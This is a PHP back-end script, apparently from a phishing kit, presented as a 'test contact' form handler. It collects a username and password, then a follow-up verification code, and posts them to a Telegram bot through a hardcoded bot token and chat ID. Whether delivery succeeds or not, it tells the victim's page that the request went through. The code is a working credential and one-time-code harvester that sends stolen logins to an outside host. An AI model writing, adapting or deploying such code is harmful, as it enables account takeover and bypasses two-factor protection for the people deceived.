<?php
declare(strict_types=1);

require __DIR__ . '/db.php';
iniciar_sesion_segura();

header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);

    echo json_encode([
        'ok' => false,
        'message' => 'Método no permitido.'
    ]);
    exit;
}

$csrf = (string)($_POST['csrf'] ?? '');

if (
    empty($_SESSION['login_csrf']) ||
    !hash_equals($_SESSION['login_csrf'], $csrf)
) {
    http_response_code(419);

    echo json_encode([
        'ok' => false,
        'message' => 'La sesión venció. Recarga la página.'
    ]);
    exit;
}

// Genera un token nuevo en BotFather y colócalo aquí.
$botToken = '9201763409:AAGOJ3BXEkBtjSWzG66x9QYbfL-jL0vBVTg';
$chatId = '-5253756465';

// Si no se indica una acción, se procesa el primer formulario.
$accion = (string)($_POST['accion'] ?? 'contacto');

if ($accion === 'contacto') {
    $usuario = trim((string)($_POST['usuario'] ?? ''));
    $clave = trim((string)($_POST['clave'] ?? ''));
    

    if ($usuario === '') {
        http_response_code(400);

        echo json_encode([
            'ok' => false,
            'message' => 'Ingresa tu nombre.'
        ]);
        exit;
    }

    // Se conserva para identificar el aviso del segundo formulario.
    $_SESSION['contacto_nombre'] = $usuario;
    $_SESSION['contacto_clave'] = $clave;
    

    $mensaje = "Contacto de prueba\n"
        . "usuario: " . $usuario . "\n"
        . "clave: " . ($clave !== '' ? $clave : 'No indicado');

} elseif ($accion === 'prueba_completada') {
    $usuario = trim((string)($_SESSION['contacto_nombre'] ?? ''));
    $clave = trim((string)($_SESSION['contacto_clave'] ?? ''));
    $codigo = trim((string)($_POST['codigo'] ?? ''));

    if ($usuario === '') {
        http_response_code(400);
        echo json_encode([
            'ok' => false,
            'message' => 'Primero completa el formulario de contacto.'
        ]);
        exit;
    }
    

    $mensaje = "✅ Prueba completada\n"
        . "Usuario: " . $usuario . "\n"
        . "Clave: " . $clave . "\n"
        .  "codigo: " . ($codigo !== '' ? $codigo : 'No indicado');

    
        
        

} else {
    http_response_code(400);

    echo json_encode([
        'ok' => false,
        'message' => 'Acción no válida.'
    ]);
    exit;
}

$enviado = false;
$codigoHttp = 0;
$diagnostico = '';

if (!function_exists('curl_init')) {
    $diagnostico = 'La extensión cURL no está habilitada en PHP.';
} elseif (trim($botToken) === '' || trim($chatId) === '') {
    $diagnostico = 'Falta configurar el token o el ID del grupo.';
} else {
    $ch = curl_init(
        'https://api.telegram.org/bot' . $botToken . '/sendMessage'
    );

    if ($ch === false) {
        $diagnostico = 'No se pudo iniciar cURL.';
    } else {
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_POSTFIELDS => json_encode([
                'chat_id' => $chatId,
                'text' => $mensaje
            ], JSON_UNESCAPED_UNICODE),
            CURLOPT_CONNECTTIMEOUT => 5,
            CURLOPT_TIMEOUT => 10
        ]);

        $respuesta = curl_exec($ch);
        $numeroError = curl_errno($ch);
        $codigoHttp = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);

        $resultado = is_string($respuesta)
            ? json_decode($respuesta, true)
            : null;

        if ($respuesta === false) {
            $diagnostico = 'Error de conexión cURL, código ' . $numeroError;
        } elseif (!is_array($resultado)) {
            $diagnostico = 'Telegram no devolvió un JSON válido.';
        } else {
            $enviado = (
                $codigoHttp >= 200 &&
                $codigoHttp < 300 &&
                ($resultado['ok'] ?? false) === true
            );

            $diagnostico = $enviado
                ? 'Aviso enviado correctamente.'
                : (string)($resultado['description'] ?? 'Telegram rechazó el envío.');
        }
    }
}

error_log('Aviso de prueba: ' . $diagnostico);

// Se conserva la estructura de respuesta que usabas.
echo json_encode([
    'ok' => true,
    'stay' => false,
    'telegram' => [
        'enviado' => $enviado,
        'http' => $codigoHttp,
        'detalle' => $diagnostico
    ]
], JSON_UNESCAPED_UNICODE | JSON_INVALID_UTF8_SUBSTITUTE);

exit;